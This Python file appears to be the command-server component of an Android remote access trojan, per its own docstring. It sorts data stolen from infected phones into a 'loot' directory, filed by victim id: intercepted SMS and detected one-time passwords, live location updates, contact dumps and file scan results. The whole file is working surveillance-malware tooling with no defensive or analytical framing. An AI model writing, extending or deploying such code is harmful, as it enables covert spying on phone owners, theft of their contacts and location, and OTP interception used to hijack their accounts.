import json
import os
from datetime import datetime

class DataProcessor:
    def __init__(self, storage_dir="./loot"):
        self.storage_dir = storage_dir
        if not os.path.exists(storage_dir):
            os.makedirs(storage_dir)

    def process_incoming_data(self, client_id: str, data: dict):
        """
        Handles incoming data from the Android RAT.
        Routes data based on its type.
        """
        data_type = data.get("type", "unknown")
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        
        print(f"[PROCESS] {client_id} | Type: {data_type}")

        if data_type == "sms_received" or data_type == "otp_detected":
            self._save_to_file("sms_logs", client_id, timestamp, data)
            
        elif data_type == "location_update" or data_type == "location_live":
            self._save_to_file("locations", client_id, timestamp, data)
            
        elif data_type == "contacts_dump":
            self._save_to_file("contacts", client_id, timestamp, data)
            
        elif data_type == "file_scan_result":
            self._save_to_file("file_scans", client_id, timestamp, data)
            
        else:
            # Generic logging for other types
            self._save_to_file("general", client_id, timestamp, data)

    def _save_to_file(self, category: str, client_id: str, timestamp: str, data: dict):
        """
        Saves processed data to a JSON file in the loot directory.
        """
        category_dir = os.path.join(self.storage_dir, category)
        if not os.path.exists(category_dir):
            os.makedirs(category_dir)
            
        filename = f"{client_id}_{timestamp}.json"
        filepath = os.path.join(category_dir, filename)
        
        try:
            with open(filepath, 'w') as f:
                json.dump(data, f, indent=4)
            print(f"[SAVED] {filepath}")
        except Exception as e:
            print(f"[ERROR] Saving data: {str(e)}")

# Singleton instance
processor = DataProcessor()
